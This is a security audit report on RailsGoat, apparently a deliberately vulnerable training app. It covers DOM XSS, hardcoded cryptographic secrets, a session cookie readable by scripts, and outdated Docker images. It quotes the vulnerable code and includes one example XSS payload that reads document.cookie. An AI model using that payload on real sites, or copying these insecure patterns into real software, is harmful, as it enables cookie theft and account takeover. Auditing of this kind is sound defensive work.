### [HIGH] DOM-based Cross-Site Scripting (XSS) via `location.hash`

- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
      // Silently fail
    }
```
- **Explanation**: The script extracts a value from the URL's hash fragment (`location.hash`), decodes it, and directly injects it into the DOM using `document.write` without any sanitization or encoding. An attacker can craft a malicious URL (e.g., `https://site.com/login#msg=<img src=x onerror=alert(document.cookie)>`) and trick a victim into clicking it. When the victim visits the URL, the malicious script executes in their browser context, allowing the attacker to steal session cookies, perform actions on behalf of the user, or redirect them to a malicious site.

## config/initializers/constants.rb

### [CRITICAL] Hardcoded Cryptographic Secrets in Source Code

- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A salt used for access token generation and an initialization vector (IV) for encryption are hardcoded directly in the source code. Anyone with access to the repository (including through a source-code leak, a public GitHub repo, or a compromised CI/CD artifact) can extract these values. With the salt, an attacker can forge or brute-force valid access tokens. With the IV, an attacker can weaken or decrypt ciphertexts that rely on it (especially if the same IV is reused). Both secrets should be loaded from environment variables or a secrets manager at runtime.

## config/initializers/key.rb

### [HIGH] Hardcoded Cryptographic Key

- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```ruby
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: A cryptographic key is hardcoded directly in the source code as a constant. Any attacker with access to the source repository (e.g., via a public Git repository, leaked source, or insider threat) can extract this key and use it to forge or decrypt protected data (e.g., tokens, encrypted payloads). Additionally, the key value is a trivially guessable sequential pattern (`1234567890` repeated), making it susceptible to brute-force or dictionary attacks even without source access. The key should be loaded from a secure secret manager or environment variable in all environments.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie accessible to client-side JavaScript (Missing HttpOnly flag)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is configured with `httponly: false`, which allows client-side scripts (e.g., via `document.cookie`) to read the session identifier. If the application is vulnerable to Cross-Site Scripting (XSS), an attacker can inject a script to steal the session cookie, leading to session hijacking and unauthorized access to the victim's account. The `httponly` flag should be set to `true` to prevent JavaScript access to the cookie.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated Base Image with Known Vulnerabilities

- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 was released in December 2019 and is well past its end-of-life (March 2022). It contains numerous known CVEs (e.g., CVE-2021-31810, CVE-2021-32094, CVE-2022-28739, etc.) affecting the Ruby core interpreter and standard library. An attacker can exploit these known vulnerabilities (e.g., HTTP request smuggling, DoS, or arbitrary code execution via crafted inputs) without needing to discover any new 0-day. The image should be updated to a currently supported Ruby version or at minimum a patched patch-level release.

---

### [LOW] Unpinned System Package Versions

- **File**: `openshift-configs/Dockerfile:2`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The system packages (`build-essential`, `libpq-dev`, `nodejs`) are installed without version pinning. This makes builds non-reproducible and means a newly introduced vulnerability in any of these packages (or their transitive dependencies) will be silently pulled in on the next build. Additionally, `nodejs` installed from the default Debian repository for the Ruby 2.6.5 image is likely a very old version with known CVEs. An attacker who can influence the package repository (or wait for a future CVE) gains a foothold in the image.
